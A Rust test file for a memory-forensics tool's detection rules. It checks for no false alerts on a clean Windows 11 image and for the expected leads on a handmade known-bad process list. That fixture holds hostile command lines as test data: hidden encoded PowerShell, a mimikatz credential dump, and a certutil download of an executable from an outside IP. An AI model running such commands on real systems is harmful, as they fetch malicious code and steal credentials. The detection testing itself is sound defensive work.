//! Benchmark for the "top leads" lens: false positives measured on a real,
//! clean Windows image, and true positives measured on a known-bad fixture.
//!
//! The clean corpus is every row that `pstree`, `pslist`, `cmdline` and
//! `netscan` returned for `Win11Dump.mem` (Windows 11, build 22000,
//! 2022-07-18, SHA-256 in the fixture). Nothing is edited: the rows are what
//! the engine printed. Regenerate with `scripts/make-clean-corpus.py`.
//!
//! Run: `cargo test --test leads_benchmark -- --nocapture`

use forensic_studio_lib::db::{FindingRow, MemRow, NetRow, ProcRow};
use forensic_studio_lib::rules::{self, Rules, DEFAULT_RULES};
use serde::Deserialize;
use std::path::PathBuf;

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct FixtureProc {
    pid: i64,
    ppid: i64,
    name: String,
    path: Option<String>,
    cmd: Option<String>,
    created_utc: Option<String>,
    depth: i64,
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct FixtureNet {
    owner: String,
    pid: i64,
    proto: String,
    local_addr: String,
    local_port: i64,
    foreign_addr: String,
    foreign_port: i64,
    state: String,
    created_utc: Option<String>,
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct FixtureMem {
    pid: i64,
    process: String,
    protection: String,
    start_vpn: String,
    end_vpn: String,
}

#[derive(Deserialize)]
struct Corpus {
    procs: Vec<FixtureProc>,
    net: Vec<FixtureNet>,
    mem: Vec<FixtureMem>,
}

fn clean_corpus() -> Corpus {
    serde_json::from_str(include_str!("fixtures/clean-win11.rows.json"))
        .expect("clean corpus fixture is valid JSON")
}

fn default_rules() -> Rules {
    Rules {
        file: serde_json::from_str(DEFAULT_RULES).unwrap(),
        path: PathBuf::from("rules.json"),
        warning: None,
    }
}

fn proc(pid: i64, ppid: i64, name: &str, path: &str, cmd: &str) -> ProcRow {
    ProcRow {
        pid,
        ppid,
        name: name.into(),
        path: Some(path.into()),
        cmd: Some(cmd.into()),
        created_utc: None,
        exited_utc: None,
        depth: 0,
        source_plugin: Some("windows.pstree.PsTree".into()),
        source_line: Some(1),
    }
}

fn as_proc_rows(corpus: &Corpus) -> Vec<ProcRow> {
    corpus
        .procs
        .iter()
        .map(|p| ProcRow {
            pid: p.pid,
            ppid: p.ppid,
            name: p.name.clone(),
            path: p.path.clone(),
            cmd: p.cmd.clone(),
            created_utc: p.created_utc.clone(),
            exited_utc: None,
            depth: p.depth,
            source_plugin: Some("windows.pstree.PsTree".into()),
            source_line: Some(1),
        })
        .collect()
}

fn as_net_rows(corpus: &Corpus) -> Vec<NetRow> {
    corpus
        .net
        .iter()
        .map(|n| NetRow {
            owner: n.owner.clone(),
            pid: n.pid,
            proto: n.proto.clone(),
            local_addr: n.local_addr.clone(),
            local_port: n.local_port,
            foreign_addr: n.foreign_addr.clone(),
            foreign_port: n.foreign_port,
            state: n.state.clone(),
            created_utc: n.created_utc.clone(),
            source_plugin: Some("windows.netscan.NetScan".into()),
            source_line: Some(1),
        })
        .collect()
}

fn as_mem_rows(corpus: &Corpus) -> Vec<MemRow> {
    corpus
        .mem
        .iter()
        .map(|m| MemRow {
            pid: m.pid,
            process: m.process.clone(),
            protection: m.protection.clone(),
            start_vpn: m.start_vpn.clone(),
            end_vpn: m.end_vpn.clone(),
            // None of the clean regions begins with MZ; see docs/LEADS-BENCHMARK.md.
            starts_mz: false,
            header_read: true,
            source_plugin: Some("windows.malware.malfind.Malfind".into()),
            source_line: Some(1),
        })
        .collect()
}

#[test]
fn a_clean_windows_image_produces_no_alert() {
    let corpus = clean_corpus();
    let procs = as_proc_rows(&corpus);
    let net = as_net_rows(&corpus);
    let mem = as_mem_rows(&corpus);
    let ev = rules::evaluate(&default_rules(), &procs, &net, &mem, Some("windows"));

    let danger: Vec<&FindingRow> = ev.findings.iter().filter(|f| f.tone == "danger").collect();
    let review: Vec<&FindingRow> = ev.findings.iter().filter(|f| f.tone == "review").collect();

    let rwx: Vec<&FindingRow> = ev
        .findings
        .iter()
        .filter(|f| f.rule_id == "MS-001")
        .collect();
    println!(
        "clean corpus: {} processes, {} connections, {} RWX regions, {} findings ({} danger, {} review), score {}",
        procs.len(),
        net.len(),
        mem.len(),
        ev.findings.len(),
        danger.len(),
        review.len(),
        ev.score
    );
    println!(
        "  MS-001 on a clean image: {} regions in {} processes",
        rwx.len(),
        {
            let mut pids: Vec<i64> = rwx.iter().map(|f| f.pid).collect();
            pids.sort_unstable();
            pids.dedup();
            pids.len()
        }
    );
    for f in &rwx {
        println!("  MS-001 review {} :: {}", f.pid, f.evidence);
    }
    for f in &ev.findings {
        println!("  {} {} {} :: {}", f.tone, f.rule_id, f.pid, f.evidence);
    }

    assert_eq!(ev.score, 0, "a clean image must not raise the risk score");
    assert!(
        danger.is_empty(),
        "false positive: {} danger finding(s) on a clean image",
        danger.len()
    );
    assert!(
        !rwx.is_empty(),
        "the clean fixture must carry the malfind rows, or MS-001 is untested"
    );
    assert!(
        rwx.iter().all(|f| f.tone == "review"),
        "MS-001 must stay a review lead, never an alert"
    );
    assert!(ev.findings.iter().all(|f| !f.evidence.trim().is_empty()));
}

#[test]
fn a_known_bad_sample_produces_the_expected_leads() {
    let procs = vec![
        proc(
            900,
            4,
            "powershell.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
        ),
        proc(
            901,
            700,
            "mimikatz.exe",
            r"C:\Users\msi\Downloads\mimikatz.exe",
            "mimikatz.exe sekurlsa::logonpasswords",
        ),
        proc(
            902,
            4,
            "svchost.exe",
            r"C:\Users\msi\AppData\Local\Temp\svchost.exe",
            "svchost.exe -k netsvcs",
        ),
        proc(
            903,
            800,
            "cmd.exe",
            r"C:\Windows\System32\cmd.exe",
            r"cmd.exe /c certutil -urlcache -f http://45.9.1.2/a.exe C:\Temp\a.exe",
        ),
        proc(
            904,
            500,
            "winword.exe",
            r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            "WINWORD.EXE /n report.docx",
        ),
        proc(
            905,
            904,
            "rundll32.exe",
            r"C:\Windows\System32\rundll32.exe",
            r"rundll32.exe C:\Users\msi\AppData\Local\Temp\a.dll,DllMain",
        ),
        proc(
            906,
            800,
            "beacon.exe",
            r"C:\ProgramData\beacon.exe",
            "beacon.exe",
        ),
    ];
    let net = vec![NetRow {
        owner: "powershell.exe".into(),
        pid: 900,
        proto: "TCPv4".into(),
        local_addr: "10.0.2.15".into(),
        local_port: 49712,
        foreign_addr: "45.9.1.2".into(),
        foreign_port: 4444,
        state: "ESTABLISHED".into(),
        created_utc: None,
        source_plugin: Some("windows.netscan.NetScan".into()),
        source_line: Some(1),
    }];
    let mem = vec![MemRow {
        pid: 905,
        process: "rundll32.exe".into(),
        protection: "PAGE_EXECUTE_READWRITE".into(),
        start_vpn: "0x1f0000".into(),
        end_vpn: "0x1f1000".into(),
        starts_mz: false,
        header_read: true,
        source_plugin: Some("windows.malware.malfind.Malfind".into()),
        source_line: Some(1),
    }];

    let ev = rules::evaluate(&default_rules(), &procs, &net, &mem, Some("windows"));
    let ids: Vec<&str> = ev.findings.iter().map(|f| f.rule_id.as_str()).collect();
    println!(
        "known-bad corpus: {} findings, score {}, rules {:?}",
        ev.findings.len(),
        ev.score,
        ids
    );

    for expected in [
        "PS-001", // encoded PowerShell
        "PS-002", // script host with a remote or staging argument
        "PS-003", // system name outside Windows
        "PS-006", // Office spawned a child
        "PS-007", // known offensive tool
        "NS-002", // backdoor port
        "MS-001", // RWX region
    ] {
        assert!(ids.contains(&expected), "missing {expected} in {ids:?}");
    }
    assert_eq!(ev.level, "high");
    assert!(ev.findings.iter().all(|f| !f.evidence.trim().is_empty()));
}

#[test]
fn review_rules_never_raise_the_score() {
    let procs = vec![proc(
        910,
        4,
        "update.exe",
        r"C:\Users\msi\AppData\Local\Temp\update.exe",
        "update.exe /silent",
    )];
    let ev = rules::evaluate(&default_rules(), &procs, &[], &[], Some("windows"));
    assert!(ev.findings.iter().any(|f| f.rule_id == "PS-005"));
    assert_eq!(ev.score, 0);
    assert_eq!(ev.level, "clean");
}
